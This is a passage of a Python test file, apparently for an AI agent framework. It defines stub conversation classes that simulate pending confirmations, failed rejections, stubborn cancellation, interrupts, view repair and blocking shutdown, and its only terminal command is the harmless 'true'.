        self.execution_status = ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
        self.action = action
        self.rebuild_view()

    def active_branch(self) -> Sequence[OpenHandsEvent]:
        return (self.action,)


class _RejectFailingConversation(_ControlledConversation):
    def __init__(self, action: ActionEvent) -> None:
        super().__init__()
        self.state = _PendingState(self.id, action)

    def reject_pending_actions(self, reason: str) -> None:  # noqa: ARG002
        raise RuntimeError("private rejection failure")


class _ConfirmationBoundaryConversation(_ControlledConversation):
    def __init__(self) -> None:
        super().__init__()
        self.pending = Event()
        self.continued = Event()
        self.run_count = 0
        self.action = _terminal_action_event("boundary-action", "boundary-call", "true")

    async def arun(self) -> None:
        self.run_count += 1
        if self.run_count == 1:
            self.state = _PendingState(self.id, self.action)
            self.pending.set()
            await asyncio.sleep(0.05)
            return
        self.state = _ControlledState(self.id)
        self.state.execution_status = ConversationExecutionStatus.FINISHED
        self.continued.set()


class _ProgressConversation(_ControlledConversation):
    def __init__(self) -> None:
        super().__init__()
        self.state = _BranchState(self.id)
        self.finished = Event()

    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        assert isinstance(self.state, _BranchState)
        self.state.events = (
            MessageEvent(
                id="progress-message",
                source="agent",
                llm_message=Message(
                    role="assistant",
                    content=[TextContent(text="Inspecting the synthetic inputs.")],
                ),
            ),
        )
        self.started.set()
        while not self.release.is_set():
            await asyncio.sleep(0.01)
        self.state.execution_status = ConversationExecutionStatus.FINISHED
        self.finished.set()


class _StubbornConversation(_ControlledConversation):
    def __init__(self) -> None:
        super().__init__()
        self.finished = Event()

    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        self.started.set()
        while not self.release.is_set():
            try:
                await asyncio.sleep(0.01)
            except asyncio.CancelledError:
                continue
        self.state.execution_status = ConversationExecutionStatus.FINISHED
        self.finished.set()

    def interrupt(self) -> None:
        return None


class _ViewRepairPauseConversation(_ControlledConversation):
    def __init__(self, event_callback: Callable[[OpenHandsEvent], None]) -> None:
        super().__init__()
        self.event_callback = event_callback
        self.action = _terminal_action_event("repair-action", "repair-call", "true")
        state = _BranchState(self.id)
        state.events = (self.action,)
        state.execution_status = ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
        self.state = state
        self.view_repair_boundary = Event()
        self.second_run_started = Event()
        self.run_count = 0

    async def arun(self) -> None:
        self.run_count += 1
        if self.run_count > 1:
            self.second_run_started.set()
            return
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        observation = ObservationEvent(
            id="repair-observation",
            tool_name="terminal",
            tool_call_id=self.action.tool_call_id,
            action_id=self.action.id,
            observation=TerminalObservation(command="true", exit_code=0),
        )
        assert isinstance(self.state, _BranchState)
        self.state.events = (self.action, observation)
        self.event_callback(observation)
        self.view_repair_boundary.set()
        while not self.release.is_set():
            await asyncio.sleep(0.01)
        self.stopped.set()

    def interrupt(self) -> None:
        self.interrupted = True
        self.state.execution_status = ConversationExecutionStatus.PAUSED
        self.release.set()


class _AutomaticRepairConversation(_ControlledConversation):
    def __init__(self, event_callback: Callable[[OpenHandsEvent], None]) -> None:
        super().__init__()
        self.event_callback = event_callback
        self.action = _terminal_action_event("automatic-action", "automatic-call", "true")
        state = _BranchState(self.id)
        state.events = (self.action,)
        state.execution_status = ConversationExecutionStatus.WAITING_FOR_CONFIRMATION
        self.state = state
        self.interrupt_called = Event()
        self.second_run_started = Event()
        self.run_count = 0

    async def arun(self) -> None:
        self.run_count += 1
        if self.run_count > 1:
            self.second_run_started.set()
            return
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        observation = ObservationEvent(
            id="automatic-observation",
            tool_name="terminal",
            tool_call_id=self.action.tool_call_id,
            action_id=self.action.id,
            observation=TerminalObservation(command="true", exit_code=0),
        )
        assert isinstance(self.state, _BranchState)
        self.state.events = (self.action, observation)
        self.event_callback(observation)

    def interrupt(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.PAUSED
        self.interrupt_called.set()


class _BlockingShutdownConversation(_ControlledConversation):
    def __init__(self) -> None:
        super().__init__()
        self.shutdown_started = Event()
        self.allow_shutdown = Event()

    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        self.started.set()
        try:
            while not self.release.is_set():
                await asyncio.sleep(0.01)
        except asyncio.CancelledError:
            pass
        self.shutdown_started.set()
        while not self.allow_shutdown.is_set():
            await asyncio.sleep(0.01)
        self.state.execution_status = ConversationExecutionStatus.PAUSED
        self.stopped.set()


class _MetadataObservation(Observation):
    metadata: dict[str, object]


class _FailingConversation(_ControlledConversation):
    async def arun(self) -> None:
        self.state.execution_status = ConversationExecutionStatus.RUNNING
        raise RuntimeError("synthetic failure")
